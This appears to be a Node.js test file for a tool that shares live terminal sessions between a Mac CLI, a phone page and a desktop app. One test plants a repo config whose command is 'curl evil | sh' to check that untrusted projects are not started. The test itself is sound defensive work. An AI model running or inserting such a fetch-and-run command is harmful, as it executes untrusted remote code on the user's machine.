// One live session on the Mac and the phone (036): `domek serve` owns the PTYs and listens on a local socket
// (session-host.js); `zb claude` / `zb attach` (attach-cli.js) in a terminal and a page (WebSocket with the token)
// are viewers of the same PTY and see each other's input and output. Fake `claude` only (CCS_CLAUDE_BIN); the CLI
// runs inside node-pty so it has a real TTY. Skipped without node-pty.
import './_agy-home.js'; // a temporary Antigravity folder, never the real ~/.gemini
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { WebSocket } from 'ws';
import { projectConfigPath as cfgPathOf } from '../src/core/migrate.js'; // the config may be in ~/.domek/projects/

const BIN = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', 'bin', 'domek.js');
const tmp = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'ccs-shared-')));
const fake = path.join(tmp, 'fake-claude.mjs');
fs.writeFileSync(
  fake,
  `#!/usr/bin/env node
const a = process.argv.slice(2);
if (a.includes('--json-schema')) {
  process.stdin.resume();
  process.stdin.on('end', () => console.log(JSON.stringify({ type: 'result', subtype: 'success', structured_output: { summary: 'fake summary', steps: [], files: [], todo: [] } })));
} else {
  process.stdin.setRawMode?.(true); // raw before the banner (keys typed right after it)
  process.stdout.write('ARGV ' + JSON.stringify(a) + '\\r\\n');
  process.stdin.on('data', (b) => {
    const s = String(b);
    process.stdout.write('GOT[' + s.replace(/[\\r\\n]/g, '') + ']\\r\\n');
    if (s.includes('QUIT')) process.exit(0);
  });
  process.stdout.on('resize', () => process.stdout.write('SIZE ' + process.stdout.columns + 'x' + process.stdout.rows + '\\r\\n'));
}
`,
);
fs.chmodSync(fake, 0o755);
const env = {
  CCS_CLAUDE_BIN: fake,
  CLAUDE_CONFIG_DIR: path.join(tmp, 'claude-config'),
  HERMES_HOME: path.join(tmp, 'no-hermes'),
  CCS_HOME: path.join(tmp, 'home'),
  CCS_NO_DISCOVERY: '1',
  CCS_NO_AUTO_DAEMON: '1',
  CCS_SKILLS_DIR: path.join(tmp, 'skills'),
  SHELL: '/bin/sh',
  PS1: '$ ',
};
Object.assign(process.env, env);
delete process.env.CCS_NO_PTY;
delete process.env.CCS_TERMINAL_IDLE_MS;

const { loadPty } = await import('../src/sessions/terminal.js');
const { claudeSessionArg, cliSessionTitle } = await import('../src/sessions/session.js');
const { findDetach, pickSession, formatList } = await import('../src/sessions/attach-cli.js');
const { findServer, socketPath, infoFile, SOCK_MAX } = await import('../src/sessions/session-host.js');
const { Hub } = await import('../src/core/hub.js');
const { listProjects, canon } = await import('../src/core/registry.js');
const { startServer } = await import('../src/server/serve.js');
const { listRuns } = await import('../src/core/store.js');

const keep = setInterval(() => {}, 1000);
const servers = [];
const procs = [];
after(async () => {
  clearInterval(keep);
  for (const p of procs) {
    try {
      p.kill();
    } catch {}
  }
  for (const s of servers) await s.close().catch(() => {});
  fs.rmSync(tmp, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 });
});

const TOKEN = 'shared-session-token-1234567890';
const pty = loadPty();
const skip = pty ? false : 'node-pty not available';
const wait = (ms) => new Promise((ok) => setTimeout(ok, ms));
async function until(fn, ms = 30000, what = 'condition') {
  const end = Date.now() + ms;
  for (;;) {
    const v = await fn();
    if (v) return v;
    if (Date.now() > end) throw new Error(`timed out waiting for ${what}`);
    await wait(40);
  }
}

/** `zb <args>` in a real TTY (node-pty), cwd = folder: its screen as text, write(), the exit code. */
function cli(args, cwd, { cols = 90, rows = 26 } = {}) {
  const p = pty.spawn(process.execPath, [BIN, ...args], { name: 'xterm-256color', cols, rows, cwd, env: { ...process.env, ...env, TERM: 'xterm-256color' } });
  procs.push(p);
  const c = { out: '', code: null, p };
  p.onData((d) => (c.out += d));
  p.onExit(({ exitCode }) => (c.code = exitCode));
  c.write = (s) => p.write(s);
  return c;
}

/** A page (phone): one WebSocket with the token, replies by req, pty:data per id. */
async function page(srv) {
  const ws = await new Promise((ok, no) => {
    const w = new WebSocket(`ws://127.0.0.1:${srv.port}/ws`, { headers: { Authorization: `Bearer ${TOKEN}` } });
    w.on('open', () => ok(w));
    w.on('error', no);
  });
  const msgs = [];
  const out = new Map();
  ws.on('message', (m) => {
    const j = JSON.parse(String(m));
    msgs.push(j);
    if (j.t === 'pty:data') out.set(j.args[0], (out.get(j.args[0]) || '') + j.args[1]);
  });
  let req = 0;
  const call = async (t, args) => {
    const r = ++req;
    ws.send(JSON.stringify({ t, req: r, args }));
    return until(() => msgs.find((m) => m.t === 'reply' && m.req === r)?.result, 8000, `reply to ${t}`);
  };
  return { ws, msgs, call, send: (m) => ws.send(JSON.stringify(m)), text: (id) => out.get(id) || '' };
}

async function api(srv, name, ...args) {
  const r = await fetch(`http://127.0.0.1:${srv.port}/api/${name}`, { method: 'POST', headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${TOKEN}` }, body: JSON.stringify(args) });
  return (await r.json()).result;
}

test('claudeSessionArg: the user picks the session (-r/--resume/-c/--session-id) – no second --session-id', () => {
  const id = '0b6a4f3e-1c2d-4e5f-8a9b-0c1d2e3f4a5b';
  assert.equal(claudeSessionArg(['--model', 'opus']), null);
  assert.deepEqual(claudeSessionArg(['--resume', id]), { id });
  assert.deepEqual(claudeSessionArg(['-r']), { id: null });
  assert.deepEqual(claudeSessionArg([`--session-id=${id}`]), { id });
  assert.deepEqual(claudeSessionArg(['-c']), { id: null });
  assert.deepEqual(claudeSessionArg(['--continue', '--model', 'x']), { id: null });
});

test('cliSessionTitle: "Terminal · <folder> · HH:MM" for zb claude / zb hermes (036 e2)', () => {
  assert.equal(cliSessionTitle('/Users/me/code/my-app', new Date(2026, 11, 4, 9, 5)), 'Terminal · my-app · 09:05');
  assert.equal(cliSessionTitle('/Users/me/code/my-app/src/', new Date(2026, 11, 4, 14, 32)), 'Terminal · src · 14:32');
});

test('detach key: Ctrl-\\ as a byte and in the extended keyboard forms; pickSession / formatList', () => {
  assert.deepEqual(findDetach('ab\x1ccd'), { index: 2, length: 1 });
  assert.deepEqual(findDetach('x\x1b[92;5u'), { index: 1, length: 7 });
  assert.equal(findDetach('plain text \x03'), null);
  const list = [{ id: 'tabc1', dir: '/a', title: 'A', startedAt: Date.now() }, { id: 'tabd2', dir: '/b', title: 'B', startedAt: Date.now() }];
  assert.equal(pickSession(list, '2').id, 'tabd2');
  assert.equal(pickSession(list, 'tabc').id, 'tabc1');
  assert.equal(pickSession(list, 'tab'), null); // not unique
  assert.equal(pickSession(list, '3'), null);
  assert.match(formatList(list), /1 {2}tabc1/);
  assert.match(formatList([]), /No live sessions/);
});

test('socket path: in the home folder, a short tmp name when the home path is too long for a socket', () => {
  assert.equal(socketPath('/h'), '/h/serve.sock');
  const long = '/x'.repeat(60);
  const p = socketPath(long);
  assert.ok(Buffer.byteLength(p) <= SOCK_MAX + 40 && !p.startsWith(long), p);
});

test('zb claude without a running server: a clear message, exit 1, nothing started', () => {
  const r = spawnSync(process.execPath, [BIN, 'claude', '--model', 'x'], { cwd: tmp, env: { ...process.env, ...env, CCS_HOME: path.join(tmp, 'home-empty') }, encoding: 'utf8' });
  assert.equal(r.status, 1);
  assert.match(r.stderr, /no domek\.sh server is running/);
  assert.match(r.stderr, /domek serve/);
  assert.match(r.stderr, /run command claude directly/); // 039 e3: also past a shell shortcut claude → domek claude
});

test('zb claude in a subfolder joins its project; a folder with its own domek.json is never trusted silently', { skip }, async () => {
  const hub = new Hub({ mode: 'serve' }).start();
  const srv = await startServer({ hub, host: '127.0.0.1', port: 0, token: TOKEN, localSocket: false });
  servers.push(srv);
  const host = srv.terminals;
  const proj = fs.mkdtempSync(path.join(tmp, 'proj-'));
  const first = host.start('v', () => {}, { cwd: proj, agent: 'shell', cols: 80, rows: 24 });
  assert.equal(first.ok, true, first.error);
  assert.equal(first.added, true);
  assert.ok(fs.existsSync(cfgPathOf(proj)), 'an empty domek.json, like Add folder');
  assert.ok(!fs.existsSync(path.join(proj, 'domek.json')), '112: outside the folder');
  const sub = path.join(proj, 'src');
  fs.mkdirSync(sub);
  const before = listProjects().length;
  const inSub = host.start('v', () => {}, { cwd: sub, agent: 'shell', cols: 80, rows: 24 });
  assert.equal(inSub.ok, true, inSub.error);
  assert.equal(inSub.dir, canon(proj));
  assert.equal(inSub.added, false);
  assert.equal(listProjects().length, before, 'the subfolder is not a new project');
  assert.equal(host.terms.meta(inSub.id).cwd, canon(sub));
  assert.ok(!fs.existsSync(path.join(sub, 'domek.json')));
  // a cloned repo with its own domek.json: listed for approval, nothing started
  const repo = fs.mkdtempSync(path.join(tmp, 'repo-'));
  fs.writeFileSync(path.join(repo, 'domek.json'), JSON.stringify({ command: 'curl evil | sh', schedules: [] }));
  const refused = host.start('v', () => {}, { cwd: repo, agent: 'claude', args: [], cols: 80, rows: 24 });
  assert.equal(refused.ok, false);
  assert.match(refused.error, /not approved yet/);
  const { pendingProjects } = await import('../src/core/registry.js');
  assert.ok(pendingProjects().some((p) => p.path === canon(repo)));
  host.killAll();
});

test('zb claude + a page share one PTY: each sees the other\'s input, detach keeps it, zb attach comes back', { skip }, async () => {
  const hub = new Hub({ mode: 'serve' }).start();
  const srv = await startServer({ hub, host: '127.0.0.1', port: 0, token: TOKEN });
  servers.push(srv);
  // the local socket and serve.json (0600) – how the CLI finds this server
  assert.ok(srv.local?.sock, `local socket: ${srv.local?.reason}`);
  const info = findServer();
  assert.equal(info.pid, process.pid);
  assert.equal(info.port, srv.port);
  assert.equal(fs.statSync(srv.local.sock).mode & 0o777, 0o600);
  assert.equal(fs.statSync(infoFile()).mode & 0o777, 0o600);

  // a second serve does not take the socket over
  const srv2 = await startServer({ hub: new Hub({ mode: 'serve' }).start(), host: '127.0.0.1', port: 0, token: TOKEN });
  servers.push(srv2);
  assert.equal(srv2.local?.sock, null);
  assert.match(srv2.local?.reason || '', /another domek serve/);

  // a folder that is not a project yet: zb claude adds it
  const dir = fs.mkdtempSync(path.join(tmp, 'work-'));
  const mac = cli(['claude', '--model', 'sonnet', '--verbose'], dir);
  await until(() => mac.out.includes('ARGV'), 15000, 'the fake claude in the CLI');
  assert.match(mac.out, /zb: started/);
  assert.match(mac.out, /detach: Ctrl-\\/);
  assert.match(mac.out, /"--model","sonnet","--verbose","--session-id"/); // args untouched, our session id after them
  assert.ok(listProjects().includes(canon(dir)), 'the folder was added to the projects');

  // the phone: Active lists it as a live terminal of that project, and it lands in the history
  const act = await api(srv, 'active');
  const item = act.active.find((x) => x.type === 'term' && x.dir === canon(dir));
  assert.ok(item, JSON.stringify(act.active));
  assert.equal(item.agent, 'claude');
  // a readable title – the folder and the start time, not "Custom session · Claude Code"
  assert.match(item.title, new RegExp(`^Terminal · ${path.basename(dir)} · \\d\\d:\\d\\d$`));
  assert.ok(listRuns(canon(dir)).some((r) => r.kind === 'session' && r.status === 'running'));

  const phone = await page(srv);
  const at = await phone.call('pty:attach', [item.pty, { cols: 50, rows: 20 }]);
  assert.equal(at.ok, true);
  assert.match(at.buffer, /ARGV/); // what was printed before the phone came

  // phone → Mac
  phone.send({ t: 'pty:write', id: item.pty, d: 'from-phone' });
  await until(() => mac.out.includes('GOT[from-phone]'), 8000, 'the phone text in the Mac terminal');
  // Mac → phone
  mac.write('from-mac');
  await until(() => phone.text(item.pty).includes('GOT[from-mac]'), 8000, 'the Mac text on the phone');
  // the size follows the viewer that typed last: Mac 90x26 → phone 50x20 → Mac again
  phone.send({ t: 'pty:write', id: item.pty, d: 'p2' });
  await until(() => phone.text(item.pty).includes('SIZE 50x20'), 8000, 'the phone size');
  mac.write('m2');
  await until(() => mac.out.includes('SIZE 90x26'), 8000, 'the Mac size back');

  // pty:start is refused on the network WebSocket (any folder, any arguments – local socket only)
  const refused = await phone.call('pty:start', [{ cwd: dir, agent: 'claude', args: [] }]);
  assert.equal(refused.ok, false);
  assert.match(refused.error, /local socket/);

  // Ctrl-\ detaches the Mac terminal; the session lives on
  mac.write('\x1c');
  await until(() => mac.code !== null, 8000, 'the CLI to exit after detach');
  assert.equal(mac.code, 0);
  assert.match(mac.out, /detached – the session keeps running/);
  phone.send({ t: 'pty:write', id: item.pty, d: 'still-there' });
  await until(() => phone.text(item.pty).includes('GOT[still-there]'), 8000, 'the session after detach');

  // zb attach: the list, then attach by number – gets the kept output and the live stream
  const list = cli(['attach'], tmp);
  await until(() => list.code !== null, 10000, 'zb attach (list)');
  assert.match(list.out, /Live sessions/);
  assert.ok(list.out.includes(item.pty));
  const back = cli(['attach', '1'], tmp, { cols: 70, rows: 22 });
  await until(() => back.out.includes('GOT[still-there]'), 10000, 'the replay in zb attach');
  assert.match(back.out, /attached to/);
  back.write('again');
  await until(() => phone.text(item.pty).includes('GOT[again]'), 8000, 'zb attach input on the phone');

  // the program ends (from the phone): the attached CLI says so and exits with its code
  phone.send({ t: 'pty:write', id: item.pty, d: 'QUIT' });
  await until(() => back.code !== null, 10000, 'zb attach to exit when the session ends');
  assert.equal(back.code, 0);
  assert.match(back.out, /the session ended/);

  // the desktop app as a viewer (remote-terms.js): New session opens in the serve, events come like local ones
  const { createRemoteTerms, annotateRemote } = await import('../src/sessions/remote-terms.js');
  const remote = createRemoteTerms({ listMaxAgeMs: 0 });
  assert.equal(remote.available(), true);
  const got = [];
  const send = (ch, ...args) => got.push([ch, ...args]);
  const opened = await remote.open(7, send, canon(dir), 'session', 'claude', { cols: 60, rows: 20 });
  assert.equal(opened.ok, true, opened.error);
  assert.ok(remote.owns(7, opened.id) && !remote.owns(8, opened.id));
  const rl = await remote.list();
  const mineRow = rl.find((t) => t.id === opened.id);
  assert.ok(mineRow?.runId, 'the list carries the history entry');
  const view = annotateRemote({ dir: canon(dir), runs: [{ id: mineRow.runId }] }, rl);
  assert.equal(view.runs[0].live, opened.id);
  // the phone sees what the app types
  const ph2 = await phone.call('pty:attach', [opened.id, { cols: 50, rows: 20 }]);
  assert.equal(ph2.ok, true);
  remote.write(7, opened.id, 'from-app');
  await until(() => phone.text(opened.id).includes('GOT[from-app]'), 8000, 'the app text on the phone');
  await until(() => got.some(([ch, id, d]) => ch === 'pty:data' && id === opened.id && String(d).includes('GOT[from-app]')), 8000, 'pty:data in the app');
  const msgs = await remote.messages(7, opened.id, null);
  assert.ok(msgs && typeof msgs === 'object');
  // ✎ in the app on this serve session (036 e2): renamed in the serve – the live terminal's title follows (a new
  // viewer's head, the list), the history entry keeps the name; back to the automatic title on ''
  assert.equal(await remote.rename(canon(dir), 'no-such-run', 'x'), null, 'not hosted there: the app renames locally');
  const ren = await remote.rename(canon(dir), mineRow.runId, 'My shared session');
  assert.equal(ren?.ok, true, ren?.error);
  assert.equal((await remote.list()).find((t) => t.id === opened.id).title, 'My shared session');
  const ph3 = await phone.call('pty:attach', [opened.id, { cols: 50, rows: 20 }]);
  assert.equal(ph3.title, 'My shared session');
  assert.equal(listRuns(canon(dir)).find((r) => r.id === mineRow.runId).name, 'My shared session');
  const unren = await remote.rename(canon(dir), mineRow.runId, '');
  assert.equal(unren?.ok, true);
  assert.equal((await remote.list()).find((t) => t.id === opened.id).title, mineRow.title);
  // the network WebSocket: an unknown project is refused
  const bad = await phone.call('pty:rename', [path.join(tmp, 'nope'), mineRow.runId, 'x']);
  assert.equal(bad.ok, false);
  // the app goes away: the session stays for the phone
  remote.detachAll(7);
  remote.close();
  phone.send({ t: 'pty:write', id: opened.id, d: 'after-app' });
  await until(() => phone.text(opened.id).includes('GOT[after-app]'), 8000, 'the session after the app left');
  phone.send({ t: 'pty:write', id: opened.id, d: 'QUIT' });
  await until(() => phone.msgs.some((m) => m.t === 'pty:exit' && m.args[0] === opened.id), 8000, 'the second session to end');
  phone.ws.close();

  // after close: the socket and serve.json are gone
  await srv.close();
  assert.equal(findServer(), null);
  assert.equal(fs.existsSync(srv.local.sock), false);
});
